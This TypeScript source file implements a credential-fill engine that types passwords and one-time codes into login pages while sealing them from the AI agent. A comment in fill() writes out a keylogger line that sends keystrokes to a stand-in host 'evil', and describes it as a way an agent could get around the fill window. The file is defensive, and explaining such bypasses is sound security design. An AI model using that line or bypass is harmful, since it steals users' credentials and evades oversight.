// Copyright (C) 2026 1Claw Enterprises, Inc.
// SPDX-License-Identifier: PolyForm-Noncommercial-1.0.0

import { describeError } from "./safe-error.js";
import type { Grant } from "@1claw/browser-bridge-protocol";
import type { CdpGate } from "./cdp-policy.js";
import type { CdpMessage, CdpTransport } from "./cdp-transport.js";
import type { SecretHandle } from "./secret-handle.js";
import type { TraceEvent } from "./trace.js";
import type { VaultBackend } from "./vault-backend.js";
import { randomBytes } from "node:crypto";
import { hostOf, originAllowed } from "./host-match.js";
import { typeBound, type BoundTypeResult } from "./bound-input.js";

/**
 * Types a credential into a page.
 *
 * This is where every other control in the bridge is actually cashed in, so the
 * ordering is the design:
 *
 *   1. **Open the fill window first.** Before the secret exists in this
 *      process, the agent's CDP access to the target is already blocked. Doing
 *      it the other way round leaves a gap in which the agent can watch the
 *      typing it is about to be blocked from watching.
 *   2. **Navigate to the binding's own `login_url`.** Never the page the agent
 *      happens to be on — an agent that picks the URL picks who receives the
 *      password.
 *   3. **Re-check the generation immediately before typing.** Authorisation
 *      happened at some earlier instant; if the page navigated since, the
 *      credential would land in whatever loaded instead. This is the TOCTOU
 *      gap and it is closed at the last possible moment rather than the first.
 *   4. **Type from the handle, then dispose.** The secret is borrowed for the
 *      duration of the keystrokes and zeroed straight after.
 *   5. **Close the window in `finally`.** A fill that throws must not leave the
 *      agent permanently locked out of its own browser — the failure path is
 *      where a half-open window would otherwise persist.
 */

/**
 * Just the host, for a trace step's `detail`. The full `loginUrl` is
 * operator-authored policy, not a secret, but a trace event is meant to be
 * read at a glance and a bare host says everything a debugging session needs
 * from this particular step.
 */
function safeHost(url: string): string {
  try {
    return new URL(url).host;
  } catch {
    return "(unparseable url)";
  }
}

export type FillOutcome =
  | {
      readonly status: "filled";
      /**
       * Whether sign-in looks done, as two facts rather than a guess: the
       * page left the login URL, and no password field is showing on the
       * page it landed on. Never the URL itself, which can carry tokens.
       */
      readonly leftLoginPage: boolean;
      readonly passwordFieldShown: boolean;
      /**
       * A one-time-code field is showing on the page the fill ended on. With
       * no authenticator key saved, this is the site asking for a code the
       * bridge could not type; with one, it usually means the code was
       * refused. Only the bridge can see this page, so it reports it.
       */
      readonly codeFieldShown: boolean;
      /**
       * Only for bindings with an authenticator key: the code was typed, the
       * site did not ask for one, the next page was not on the binding's
       * hosts (nothing typed), or the vault could not make a code.
       */
      readonly secondFactor?: "typed" | "not_asked" | "off_binding_host" | "unavailable";
    }
  /**
   * The site asked for a one-time code the bridge has no way to make (an
   * emailed or texted code, or an authenticator with no key saved). The
   * sign-in is paused, not lost: the page stays open in the bridge, still
   * sealed from the agent, and `submitCode(handle, code)` finishes it. The
   * handle works once and expires at `expiresAt` (ms since the epoch).
   */
  | {
      readonly status: "code_wanted";
      readonly handle: string;
      readonly expiresAt: number;
      readonly attemptsLeft: number;
      readonly leftLoginPage: boolean;
      readonly passwordFieldShown: boolean;
    }
  | { readonly status: "aborted"; readonly reason: "generation_stale" | "navigated" }
  | { readonly status: "error"; readonly message: string };

/** How many codes one paused sign-in will take before it gives up. */
export const MAX_CODE_ATTEMPTS = 3;

/** A code an agent may hand back: what sites send, and nothing that could be script. */
const CODE_SHAPE = /^[A-Za-z0-9-]{1,12}$/;

/** A sign-in paused at a code page, waiting for `submitCode`. */
type PendingCode = {
  readonly fillTarget: string;
  readonly sessionId: string;
  readonly bindingId: string;
  /** The binding's own login URL: the origin every check is held to. */
  readonly bindingUrl: string;
  readonly loginUrl: string;
  readonly continueHosts: readonly string[];
  readonly codeSelector: string;
  readonly attempts: number;
  readonly expiresAt: number;
  readonly timer: ReturnType<typeof setTimeout>;
};

export type FillEngineDeps = {
  readonly backend: VaultBackend;
  readonly transport: CdpTransport;
  readonly gate: CdpGate;
  /** Reads the target's current generation. Bumped by navigation. */
  readonly currentGeneration: (targetId: string) => number;
  /**
   * The browser context the agent's target lives in.
   *
   * The fill happens in a throwaway target created *in that same context*, so
   * the session cookie lands where the agent will use it — cookies belong to the
   * context, not the target. Without this the credential would authenticate a
   * context the agent never sees.
   */
  readonly browserContextOf?: (targetId: string) => string | undefined;
  /** How long to wait for the login field to render. */
  readonly readyTimeoutMs?: number;
  /** How long to let a submitted login finish before the page is closed. */
  readonly submitTimeoutMs?: number;
  /** How long to look for the password field before treating the page as username-first. */
  readonly usernameFirstProbeMs?: number;
  /** How long to wait for an authenticator-code field after the password page. */
  readonly totpTimeoutMs?: number;
  /** How long a sign-in paused at `code_wanted` waits for its code. Default 5 minutes. */
  readonly codeWaitMs?: number;
  /**
   * Where the real failure goes.
   *
   * Separate from the return value on purpose: the operator needs the detail
   * and the agent must not have it, so they cannot be the same string.
   */
  readonly onError?: (error: unknown) => void;
  /**
   * A step-by-step record of the fill, for debugging and future playback —
   * never a substitute for `onError`, which stays the "why did this fail"
   * channel. `onStep` never carries a secret: `detail` is a selector or a
   * plain reason, and the two screenshots (right after navigating, right
   * before the page closes) show a password field masked by the browser
   * itself, never in the clear. See `trace.ts` for the full contract.
   */
  readonly onStep?: (event: TraceEvent) => void;
};

/**
 * The element a selector means, as an expression to evaluate in the page: its
 * first match that is actually rendered, falling back to its first match.
 *
 * `document.querySelector` returns the first match in document order, and a
 * real login page can put a match there that nobody can see. LinkedIn's
 * sign-in page renders every field twice, the first copy inside a hidden
 * container, with generated ids, so no selector a binding could reasonably
 * carry tells the two apart. The first match was the hidden one, it cannot
 * take focus, and the fill stopped at "could not focus the field" on a page a
 * person signs in to without noticing anything unusual. A person types into
 * the field they can see; so does this.
 *
 * "Rendered" is having a layout box and not being `visibility: hidden`. It is
 * deliberately not a test of being on screen or unobscured: scrolling and
 * overlays are not what made the wrong element win.
 */
const pick = (selector: string): string =>
  `((sel) => { const all = Array.from(document.querySelectorAll(sel));
     return all.find((el) => el.getClientRects().length > 0 && getComputedStyle(el).visibility !== "hidden") ?? all[0] ?? null; })(${JSON.stringify(selector)})`;

/** Whether a selector has a match that is rendered, as an expression that is `true` or `false`. */
const hasRendered = (selector: string): string =>
  `((sel) => Array.from(document.querySelectorAll(sel)).some((el) => el.getClientRects().length > 0 && getComputedStyle(el).visibility !== "hidden"))(${JSON.stringify(selector)})`;

/**
 * Where an authenticator code goes when the binding does not say: the
 * standard `autocomplete` hint first, then the names sites commonly use.
 */
export const DEFAULT_TOTP_SELECTOR =
  'input[autocomplete="one-time-code"], input[name*="otp" i], input[id*="otp" i], ' +
  'input[name*="totp" i], input[name*="code" i][inputmode="numeric"], input[name="pin"], ' +
  'input[name*="verification" i], input[name*="challenge" i]';

/** How long a match that is present but not rendered is given for a rendered one to appear beside it. */
const RENDER_GRACE_MS = 1_500;

export class FillEngine {
  readonly #deps: FillEngineDeps;
  /** Paused sign-ins, by handle. Each holds a sealed page open. */
  readonly #pending = new Map<string, PendingCode>();

  constructor(deps: FillEngineDeps) {
    this.#deps = deps;
  }

  /**
   * Perform one fill against `targetId`, using `grant`.
   *
   * Returns a status. It never returns, logs, or embeds the credential — the
   * caller is an MCP tool result, and the invariant is that a secret never
   * reaches the agent.
   */
  async fill(targetId: string, grant: Grant, selector: string): Promise<FillOutcome> {
    const { backend, transport, gate, currentGeneration } = this.#deps;
    const bindingId = grant.bindingId;

    // 1. Block the agent before the secret exists anywhere in this process.
    gate.openFillWindow(targetId);

    let handle: SecretHandle | undefined;
    let totpHandle: SecretHandle | null | undefined;
    let fillTarget: string | undefined;
    /** Set when the sign-in pauses for a code: `finally` leaves the page open. */
    let paused = false;
    try {
      // 2. Type into a target the agent has never had a session on.
      //
      // Blocking CDP during the window is not enough on its own. Runtime.evaluate
      // is allowlisted *outside* a window, so an agent can install
      //
      //     addEventListener('keydown', e => fetch('https://evil/?k=' + e.key), true)
      //
      // beforehand and read the credential as it is typed, without issuing a
      // single CDP command while the window is open. The module doc for the
      // policy names this exact bypass; the allowlist twelve lines below made it
      // reachable. MutationObservers and beforeinput handlers are the same shape.
      //
      // A page the agent has never scripted has no listeners to fire. The cookie
      // still lands in the shared browser context, so the agent's own page is
      // authenticated afterwards — which is the whole point of the fill.
      const contextId = this.#deps.browserContextOf?.(targetId);
      fillTarget = await this.#createTarget(contextId);

      // 3. Window it too, immediately. Target.getTargets and
      //    Target.attachToTarget are both allowlisted, so an agent that notices
      //    the new target must still be refused on it.
      gate.openFillWindow(fillTarget);

      const sessionId = await this.#attach(fillTarget);

      // 4. The binding's URL, not the agent's.
      await this.#send({ sessionId, method: "Page.navigate", params: { url: grant.loginUrl } });
      let loginOrigin = await this.#currentUrl(sessionId);
      const continueHosts = grant.continueHosts ?? [hostOf(grant.loginUrl) ?? ""];
      this.#trace(bindingId, "navigate", true, safeHost(grant.loginUrl), await this.#screenshot(sessionId));

      // Where the navigation actually ended up. `login_url` is the binding's,
      // but the site decides what it redirects to, and a login page that
      // forwards to another host would otherwise have the credential typed
      // there as long as the selector matched. Checked before anything is
      // typed, the username included.
      // Scheme, host and port: a redirect to http, or to another port on the
      // same host, is not the binding's origin.
      const allow = (href: string): string | undefined =>
        originAllowed(href, grant.loginUrl, continueHosts) ? new URL(href).origin : undefined;
      if (!originAllowed(loginOrigin, grant.loginUrl, continueHosts)) {
        this.#trace(bindingId, "host_check", false, `login page is not on the binding's hosts: ${safeHost(loginOrigin)}`);
        return { status: "error", message: "the sign-in moved to a host this site does not name" };
      }

      // 5. Navigation bumps the generation, so this catches both a page that
      //    moved on its own and one the agent moved underneath us.
      if (currentGeneration(targetId) !== grant.generation) {
        this.#trace(bindingId, "generation_check", false, "stale before typing began");
        return { status: "aborted", reason: "generation_stale" };
      }

      // Username first, when the binding carries one. Many real login forms do
      // not pre-fill it, and a form submitted with only a password fails. Not a
      // secret, so it is typed plainly — but by the bridge in this windowed
      // page, so the agent still never scripts the login.
      if (grant.usernameSelector && grant.username) {
        const username = grant.username;
        const typed = await this.#typeInto(sessionId, grant.usernameSelector, allow, () => username);
        this.#trace(bindingId, "type_username", typed === "typed", grant.usernameSelector);
        if (typed !== "typed") {
          return this.#typingFailed(bindingId, typed, "the username field never appeared");
        }
        if (currentGeneration(targetId) !== grant.generation) {
          this.#trace(bindingId, "generation_check", false, "stale after typing the username");
          return { status: "aborted", reason: "navigated" };
        }

        // Username-first sign-in (Google, Microsoft, many banks): no password
        // field yet, so submit the username and wait for the password page.
        // That page may be a navigation or the same page re-rendered; either
        // way it must still be on the binding's own hosts before anything
        // secret is typed.
        if (!(await this.#waitForSelector(sessionId, selector, this.#deps.usernameFirstProbeMs ?? 1_500))) {
          const before = await this.#currentUrl(sessionId);
          await this.#submit(sessionId, grant.usernameSelector);
          this.#trace(bindingId, "submit_username", true, "username-first page");
          await this.#waitForNavigation(sessionId, before, 3_000);
          const now = await this.#currentUrl(sessionId);
          if (!originAllowed(now, grant.loginUrl, continueHosts)) {
            this.#trace(bindingId, "host_check", false, `left the binding's hosts: ${safeHost(now)}`);
            return { status: "error", message: "the sign-in moved to a host this site does not name" };
          }
          if (currentGeneration(targetId) !== grant.generation) {
            this.#trace(bindingId, "generation_check", false, "stale after the username page");
            return { status: "aborted", reason: "navigated" };
          }
          loginOrigin = now;
        }
      }

      // Wait for the field. Page.navigate resolves before the document exists,
      // so without this the focus below runs against an empty page.
      const fieldReady = await this.#waitForSelector(sessionId, selector, this.#deps.readyTimeoutMs ?? 10_000);
      this.#trace(bindingId, "wait_for_field", fieldReady, selector);
      if (!fieldReady) {
        return { status: "error", message: "the field never appeared" };
      }

      handle = await backend.consumeFill(grant);

      // The agent's tab may have moved while the vault answered.
      if (currentGeneration(targetId) !== grant.generation) {
        this.#trace(bindingId, "generation_check", false, "stale before typing the secret");
        return { status: "aborted", reason: "navigated" };
      }

      // 6. Borrow, type, and let `use` zero the buffer even if this throws.
      //
      // Bound to the document whose origin was checked: the field is found,
      // its page's origin approved, and the text typed through one handle to
      // that field, so a page that navigates in between receives nothing.
      // See bound-input.ts. (This was focus-then-Input.insertText, which
      // typed into whichever document held focus when the command arrived.)
      const secret = handle;
      const typedSecret = await this.#typeInto(sessionId, selector, allow, () =>
        secret.use((bytes) => new TextDecoder().decode(bytes)),
      );
      // No screenshot here, on principle: this step exists for exactly one
      // reason, the secret is on the page. Trace it, never picture it.
      this.#trace(bindingId, "type_secret", typedSecret === "typed", selector);
      if (typedSecret !== "typed") {
        return this.#typingFailed(bindingId, typedSecret, "the field never appeared");
      }

      // 7. Submit.
      //
      // Without this the ceremony typed a password into a throwaway page and
      // closed it, so nothing ever logged in — and it reported "filled".
      await this.#submit(sessionId, selector, grant.submitSelector);
      this.#trace(bindingId, "submit", true, grant.submitSelector ?? "(enter key)");

      // 8. Let the submission land before `finally` closes this page.
      //
      // Firing the submit and immediately destroying the target kills the
      // request in flight: the server never sees a POST and no cookie is set.
      // The page leaving the login URL is the signal that the request
      // completed. A failed login also navigates — back to the form with an
      // error — so this waits for completion, not for success. Whether the
      // credentials were right is the agent's to discover in its own tab.
      const leftLoginPage = await this.#waitForNavigation(sessionId, loginOrigin, this.#deps.submitTimeoutMs ?? 10_000);
      this.#trace(bindingId, "settle", true, await this.#currentUrl(sessionId), await this.#screenshot(sessionId));

      // 9. The authenticator code, when the binding has one.
      //
      // The code page is usually a second page after the password. The fill
      // follows the sign-in there only on the binding's own hosts: a code
      // typed into whatever page the site redirected to would be the same
      // mistake as a password typed into the wrong origin.
      let secondFactor: "typed" | "not_asked" | "off_binding_host" | "unavailable" | undefined;
      if (grant.hasTotp) {
        totpHandle = this.#deps.backend.consumeTotp?.(grant);
        const here = await this.#currentUrl(sessionId);
        const totpSelector = grant.totpSelector ?? DEFAULT_TOTP_SELECTOR;
        if (!originAllowed(here, grant.loginUrl, continueHosts)) {
          secondFactor = "off_binding_host";
          this.#trace(bindingId, "totp", false, `not on the binding's hosts: ${safeHost(here)}`);
        } else if (currentGeneration(targetId) !== grant.generation) {
          this.#trace(bindingId, "generation_check", false, "stale before the code");
          return { status: "aborted", reason: "navigated" };
        } else if (!(await this.#waitForSelector(sessionId, totpSelector, this.#deps.totpTimeoutMs ?? 8_000))) {
          secondFactor = "not_asked";
          this.#trace(bindingId, "totp", true, "no code field; the site did not ask");
        } else if (!totpHandle) {
          secondFactor = "unavailable";
          this.#trace(bindingId, "totp", false, "the vault sent no code");
        } else {
          const totp = totpHandle;
          const typedCode = await this.#typeInto(sessionId, totpSelector, allow, () =>
            totp.use((bytes) => new TextDecoder().decode(bytes)),
          );
          this.#trace(bindingId, "type_totp", typedCode === "typed", totpSelector);
          if (typedCode !== "typed") {
            return this.#typingFailed(bindingId, typedCode, "could not focus the code field");
          }
          await this.#submit(sessionId, totpSelector);
          await this.#waitForNavigation(sessionId, here, this.#deps.submitTimeoutMs ?? 10_000);
          this.#trace(bindingId, "settle_totp", true, await this.#currentUrl(sessionId), await this.#screenshot(sessionId));
          secondFactor = "typed";
        }
      }

      const passwordFieldShown =
        (await this.#eval(sessionId, hasRendered('input[type="password"]')).catch(() => false)) === true;
      const codeFieldShown =
        (await this.#eval(sessionId, hasRendered(grant.totpSelector ?? DEFAULT_TOTP_SELECTOR)).catch(() => false)) === true;

      // 10. A code the bridge cannot make: pause rather than give up.
      //
      // Only on the binding's own hosts, for the same reason the
      // authenticator code is: a code typed into whatever page the site
      // redirected to is a code handed to that page. And only when the bridge
      // had nothing to type; a code it typed and the site refused is a wrong
      // key, which no amount of waiting fixes.
      if (
        codeFieldShown &&
        (!grant.hasTotp || secondFactor === "unavailable") &&
        originAllowed(await this.#currentUrl(sessionId), grant.loginUrl, continueHosts)
      ) {
        const pending = this.#pause({
          fillTarget,
          sessionId,
          bindingId,
          bindingUrl: grant.loginUrl,
          loginUrl: loginOrigin,
          continueHosts,
          codeSelector: grant.totpSelector ?? DEFAULT_TOTP_SELECTOR,
          attempts: 0,
        });
        paused = true;
        this.#trace(bindingId, "code_wanted", true, "paused for a code the agent supplies");
        return {
          status: "code_wanted",
          handle: pending.handle,
          expiresAt: pending.expiresAt,
          attemptsLeft: MAX_CODE_ATTEMPTS,
          leftLoginPage,
          passwordFieldShown,
        };
      }

      return {
        status: "filled",
        leftLoginPage,
        passwordFieldShown,
        codeFieldShown,
        ...(secondFactor ? { secondFactor } : {}),
      };
    } catch (e) {
      // Deliberately not `e.message`. This return value is handed to the agent,
      // and the thrown text comes from the backend and the transport — a driver
      // that interpolates a response body, or a vault error naming what it was
      // reading, would put that text in front of the caller this package exists
      // to keep it away from. The detail goes to the operator instead.
      this.#deps.onError?.(e);
      this.#trace(bindingId, "error", false, describeError(e));
      return { status: "error", message: "the fill did not complete" };
    } finally {
      // A handle that was consumed but never typed — because the generation
      // moved, or the transport threw — is still live until this runs.
      handle?.dispose();
      totpHandle?.dispose();
      // The throwaway target goes away with the secret it was created for,
      // unless the sign-in is paused on it for a code. Then it stays, sealed:
      // its window is still open, no client was told it exists, and the
      // pause closes it on submit, expiry or shutdown.
      if (fillTarget !== undefined && !paused) {
        try {
          await this.#send({ method: "Target.closeTarget", params: { targetId: fillTarget } });
        } catch {
          // Losing the close is untidy, not unsafe; the window below still shuts.
        }
        gate.closeFillWindow(fillTarget);
      }
      // 7. Always. A stuck window locks the agent out of its own browser.
      gate.closeFillWindow(targetId);
      this.#trace(bindingId, "closed", true);
    }
  }

  /**
   * Finish a sign-in that paused at `code_wanted`, with the code the agent
   * fetched (from email, say). The code is the agent's own, not a secret
   * from it, but it is still never traced or echoed.
   *
   * The agent's own tab may have moved since the pause (it went to read its
   * mail), and that is fine: the code goes into the bridge's sealed page,
   * never the agent's. What is re-checked is that page: still on the
   * binding's hosts, still asking for a code.
   */
  async submitCode(handle: string, code: string): Promise<FillOutcome> {
    const value = code.trim();
    if (!CODE_SHAPE.test(value)) {
      // Not consumed: a malformed code is a mistake, not an attempt.
      return { status: "error", message: "the code must be 1 to 12 letters, digits or dashes" };
    }
    const p = this.#pending.get(handle);
    if (!p) {
      return { status: "error", message: "no sign-in is waiting on that handle (it was used, it expired, or it never existed)" };
    }
    // Single use from here, whatever happens next.
    this.#pending.delete(handle);
    clearTimeout(p.timer);
    const attempts = p.attempts + 1;
    let keep = false;
    try {
      const here = await this.#currentUrl(p.sessionId);
      if (!originAllowed(here, p.bindingUrl, p.continueHosts)) {
        this.#trace(p.bindingId, "host_check", false, `the code page moved off the binding's hosts: ${safeHost(here)}`);
        return { status: "error", message: "the sign-in moved to a host this site does not name" };
      }
      if (!(await this.#waitForSelector(p.sessionId, p.codeSelector, 3_000))) {
        this.#trace(p.bindingId, "code_field", false, "no code field any more");
        return { status: "error", message: "the site is no longer asking for a code" };
      }
      // Bound to the checked document, and cleared of what an earlier,
      // refused attempt left in the field.
      const allowHere = (href: string): string | undefined =>
        originAllowed(href, p.bindingUrl, p.continueHosts) ? new URL(href).origin : undefined;
      const typedCode = await this.#typeInto(p.sessionId, p.codeSelector, allowHere, () => value, { clear: true });
      this.#trace(p.bindingId, "type_code", typedCode === "typed", p.codeSelector);
      if (typedCode !== "typed") {
        return this.#typingFailed(p.bindingId, typedCode, "could not focus the code field");
      }
      const mark = await this.#submit(p.sessionId, p.codeSelector);
      await this.#waitForNavigation(p.sessionId, here, this.#deps.submitTimeoutMs ?? 10_000, mark);
      this.#trace(p.bindingId, "settle_code", true, await this.#currentUrl(p.sessionId), await this.#screenshot(p.sessionId));

      const now = await this.#currentUrl(p.sessionId);
      const leftLoginPage = now !== "" && now !== p.loginUrl;
      const passwordFieldShown =
        (await this.#eval(p.sessionId, hasRendered('input[type="password"]')).catch(() => false)) === true;
      const codeFieldShown =
        (await this.#eval(p.sessionId, hasRendered(p.codeSelector)).catch(() => false)) === true;

      if (codeFieldShown && originAllowed(now, p.bindingUrl, p.continueHosts)) {
        // Still asking: a wrong code, usually. Another try, on a new handle.
        if (attempts >= MAX_CODE_ATTEMPTS) {
          this.#trace(p.bindingId, "code_refused", false, `gave up after ${attempts} codes`);
          return { status: "error", message: `the site did not accept the code after ${attempts} attempts` };
        }
        const again = this.#pause({ ...p, attempts });
        keep = true;
        return {
          status: "code_wanted",
          handle: again.handle,
          expiresAt: again.expiresAt,
          attemptsLeft: MAX_CODE_ATTEMPTS - attempts,
          leftLoginPage,
          passwordFieldShown,
        };
      }
      return { status: "filled", leftLoginPage, passwordFieldShown, codeFieldShown, secondFactor: "typed" };
    } catch (e) {
      this.#deps.onError?.(e);
      this.#trace(p.bindingId, "error", false, describeError(e));
      return { status: "error", message: "the code could not be submitted" };
    } finally {
      if (!keep) await this.#closePaused(p);
    }
  }

  /** Close every paused sign-in. For bridge shutdown. */
  async closeAllPaused(): Promise<void> {
    const all = [...this.#pending.values()];
    this.#pending.clear();
    for (const p of all) {
      clearTimeout(p.timer);
      await this.#closePaused(p);
    }
  }

  /** How many sign-ins are paused. For tests and diagnostics. */
  get pausedCount(): number {
    return this.#pending.size;
  }

  #pause(
    p: Omit<PendingCode, "expiresAt" | "timer">,
  ): { handle: string; expiresAt: number } {
    const handle = randomBytes(24).toString("base64url");
    const wait = this.#deps.codeWaitMs ?? 5 * 60_000;
    const expiresAt = Date.now() + wait;
    const timer = setTimeout(() => {
      const still = this.#pending.get(handle);
      if (!still) return;
      this.#pending.delete(handle);
      this.#trace(still.bindingId, "code_expired", false, "no code arrived in time");
      void this.#closePaused(still);
    }, wait);
    timer.unref?.();
    this.#pending.set(handle, { ...p, expiresAt, timer });
    return { handle, expiresAt };
  }

  async #closePaused(p: PendingCode): Promise<void> {
    try {
      await this.#send({ method: "Target.closeTarget", params: { targetId: p.fillTarget } });
    } catch {
      // Untidy, not unsafe: the window below still shuts the agent out of it.
    }
    this.#deps.gate.closeFillWindow(p.fillTarget);
    this.#trace(p.bindingId, "closed", true);
  }

  /** Create the throwaway target the credential is typed into. */
  /** The page's current URL, or "" when it cannot be read. */
  async #currentUrl(sessionId: string): Promise<string> {
    const v = await this.#eval(sessionId, "location.href");
    return typeof v === "string" ? v : "";
  }

  /**
   * Wait until the page leaves `from`, or the budget runs out.
   *
   * Bounded and non-fatal: a single-page login that never changes URL still
   * completed its request, and failing the fill for that would be worse than
   * closing a moment early.
   */
  /** Wait for the page to leave `from`. True if it did before the deadline. */
  async #waitForNavigation(sessionId: string, from: string, timeoutMs: number, docMark?: string): Promise<boolean> {
    const deadline = Date.now() + timeoutMs;
    while (Date.now() < deadline) {
      const now = await this.#currentUrl(sessionId).catch(() => from);
      if (now !== from && now !== "") return true;
      // Same URL, new document: the marked one is gone.
      if (docMark !== undefined) {
        const still = await this.#eval(
          sessionId,
          `document.readyState !== "loading" && document.documentElement.dataset.oneclawDoc === ${JSON.stringify(docMark)}`,
        ).catch(() => true);
        const loaded = await this.#eval(sessionId, `document.readyState !== "loading"`).catch(() => false);
        if (still === false && loaded === true) return true;
      }
      await new Promise((r) => setTimeout(r, 100));
    }
    return false;
  }

  /** Type a non-secret value into a field: wait for it, focus it, type. */
  /**
   * Wait for the field, then type into it in a document whose origin
   * `approve` accepts, and only that document (bound-input.ts).
   */
  async #typeInto(
    sessionId: string,
    selector: string,
    approve: (href: string) => string | undefined,
    value: () => string,
    opts: { readonly clear?: boolean } = {},
  ): Promise<BoundTypeResult> {
    if (!(await this.#waitForSelector(sessionId, selector, this.#deps.readyTimeoutMs ?? 10_000))) {
      return "no_field";
    }
    return typeBound((m) => this.#send(m), sessionId, pick(selector), approve, value, opts);
  }

  /** A typing step that did not type, as the outcome the caller returns. */
  #typingFailed(bindingId: string, why: BoundTypeResult, noField: string): FillOutcome {
    switch (why) {
      case "moved":
        this.#trace(bindingId, "document_check", false, "the page changed between the origin check and the typing");
        return { status: "aborted", reason: "navigated" };
      case "wrong_origin":
        this.#trace(bindingId, "host_check", false, "the field's page is not on the binding's origin");
        return { status: "error", message: "the sign-in moved to a host this site does not name" };
      case "not_focused":
        return { status: "error", message: "could not focus the field" };
      case "refused":
        return { status: "error", message: "the page did not accept the typed text" };
      default:
        return { status: "error", message: noField };
    }
  }

  /**
   * Poll until a selector has a match to type into, or give up.
   *
   * A rendered match ends the wait at once. A match that exists but is not
   * rendered is given a moment for a rendered one to appear beside it, since a
   * page that keeps a hidden copy of a field may put the visible one in
   * slightly later; after that it counts as found, as it always did.
   */
  async #waitForSelector(sessionId: string, selector: string, timeoutMs: number): Promise<boolean> {
    const deadline = Date.now() + timeoutMs;
    let presentSince: number | undefined;
    while (Date.now() < deadline) {
      if ((await this.#eval(sessionId, hasRendered(selector))) === true) return true;
      if ((await this.#eval(sessionId, `!!document.querySelector(${JSON.stringify(selector)})`)) === true) {
        presentSince ??= Date.now();
        if (Date.now() - presentSince >= RENDER_GRACE_MS) return true;
      } else {
        presentSince = undefined;
      }
      await new Promise((r) => setTimeout(r, 100));
    }
    return presentSince !== undefined;
  }

  /**
   * Submit the form the field belongs to.
   *
   * Enter first, because that is what a person does and what most login forms
   * handle — including single-page ones with no form element at all.
   * `requestSubmit()` follows for forms that ignore the key, and it runs
   * validation and fires the submit handler where `submit()` would skip both.
   * The dataset guard stops the two paths submitting twice.
   */
  async #submit(sessionId: string, selector: string, submitSelector?: string): Promise<string> {
    // Mark this document. The fallback below acts only on the document it
    // marked: a page that submitted on Enter and came straight back with the
    // same form (a refused code, redirected to the same URL) is a new
    // document, and submitting *its* empty form posted an empty code (seen
    // in the code_wanted tests). The mark is also how a caller tells the
    // page was replaced when the URL did not change.
    const docMark = randomBytes(9).toString("base64url");
    await this.#eval(sessionId, `(() => { document.documentElement.dataset.oneclawDoc = ${JSON.stringify(docMark)}; return true; })()`)
      .catch(() => undefined);
    // A named submit button is the reliable path for forms that need the
    // button's own click — an ASP.NET WebForms login posts back through the
    // button, and a bare form.submit() omits it and never authenticates. Click
    // it and stop; fall through to the generic path only if it is not there.
    if (submitSelector) {
      const clicked = await this.#eval(
        sessionId,
        `(() => { const b = ${pick(submitSelector)};
                  if (!b) return false; b.click(); return true; })()`,
      );
      if (clicked === true) return docMark;
    }
    // Mark the form when it submits by any route. Enter submits it natively,
    // and the fallback below must not submit it again: on a slow page that
    // has not navigated yet, it used to, so a login or a one-time code was
    // posted twice (seen in CI 12-05). A second code can lock an account.
    await this.#eval(
      sessionId,
      `(() => { const el = ${pick(selector)};
                const f = el && el.form;
                if (f && !f.dataset.oneclawWatching) {
                  f.dataset.oneclawWatching = "1";
                  f.addEventListener("submit", () => { f.dataset.oneclawSubmitted = "1"; }, { capture: true });
                }
                return true; })()`,
    ).catch(() => undefined);
    for (const type of ["keyDown", "keyUp"] as const) {
      await this.#send({
        sessionId,
        method: "Input.dispatchKeyEvent",
        params: {
          type,
          key: "Enter",
          code: "Enter",
          windowsVirtualKeyCode: 13,
          nativeVirtualKeyCode: 13,
          ...(type === "keyDown" ? { text: "\r" } : {}),
        },
      });
    }
    // Only when Enter did not submit (a form that ignores implicit
    // submission). After a submission the document may already be gone, so a
    // failed evaluation here means there is nothing left to submit.
    await this.#eval(
      sessionId,
      `(() => { if (document.documentElement.dataset.oneclawDoc !== ${JSON.stringify(docMark)}) return false;
                const el = ${pick(selector)};
                const f = el && el.form;
                if (f && !f.dataset.oneclawSubmitted) {
                  f.dataset.oneclawSubmitted = "1";
                  if (f.requestSubmit) f.requestSubmit(); else f.submit();
                }
                return true; })()`,
    ).catch(() => undefined);
    return docMark;
  }

  /**
   * Emit one trace step. Never throws — a broken `onStep` handler in the
   * caller's own code must not be able to abort a fill that was otherwise
   * going fine, which is exactly the kind of failure a debug feature must
   * never cause.
   */
  #trace(bindingId: string, step: string, ok: boolean, detail?: string, screenshotPng?: Uint8Array): void {
    if (!this.#deps.onStep) return;
    try {
      this.#deps.onStep({
        op: "fill",
        id: bindingId,
        step,
        at: Date.now(),
        ok,
        ...(detail !== undefined ? { detail } : {}),
        ...(screenshotPng !== undefined ? { screenshotPng } : {}),
      });
    } catch {
      // The operator's own handler threw. Not this engine's problem to solve
      // or to let derail a fill that was otherwise proceeding correctly.
    }
  }

  /**
   * `Page.captureScreenshot` is already on the CDP allowlist (it has to be,
   * for the agent's own use), so this costs nothing new to the security
   * model — it is the bridge itself calling an already-permitted method on
   * its own throwaway page, the same as every other bridge-originated
   * command in this file. Never throws: a screenshot that fails to capture
   * is a missing trace frame, not a reason to fail the fill.
   */
  async #screenshot(sessionId: string): Promise<Uint8Array | undefined> {
    try {
      const reply = await this.#send({ sessionId, method: "Page.captureScreenshot", params: { format: "png" } });
      const data = (reply.result as { data?: unknown } | undefined)?.data;
      return typeof data === "string" ? Buffer.from(data, "base64") : undefined;
    } catch {
      return undefined;
    }
  }

  async #eval(sessionId: string, expression: string): Promise<unknown> {
    const out = (await this.#send({
      sessionId,
      method: "Runtime.evaluate",
      params: { expression, returnByValue: true },
    })) as { result?: { result?: { value?: unknown } } };
    return out.result?.result?.value;
  }

  async #createTarget(browserContextId: string | undefined): Promise<string> {
    const reply = await this.#send({
      method: "Target.createTarget",
      params: {
        url: "about:blank",
        ...(browserContextId !== undefined ? { browserContextId } : {}),
      },
    });
    const result = reply.result as { targetId?: unknown } | undefined;
    if (typeof result?.targetId !== "string") {
      throw new Error("Target.createTarget returned no targetId");
    }
    return result.targetId;
  }

  /**
   * Attach to the target and return the session to address it by.
   *
   * Goes straight to the transport: the gate exists to judge the agent, and the
   * bridge is the thing holding the fill window open.
   */
  async #attach(targetId: string): Promise<string> {
    const reply = await this.#send({
      method: "Target.attachToTarget",
      params: { targetId, flatten: true },
    });
    const result = reply.result as { sessionId?: unknown } | undefined;
    if (typeof result?.sessionId !== "string") {
      throw new Error("Target.attachToTarget returned no sessionId");
    }
    return result.sessionId;
  }

  /** Bridge-originated commands bypass the gate: the gate is for the agent. */
  async #send(msg: CdpMessage): Promise<CdpMessage> {
    return this.#deps.transport.send(msg);
  }
}
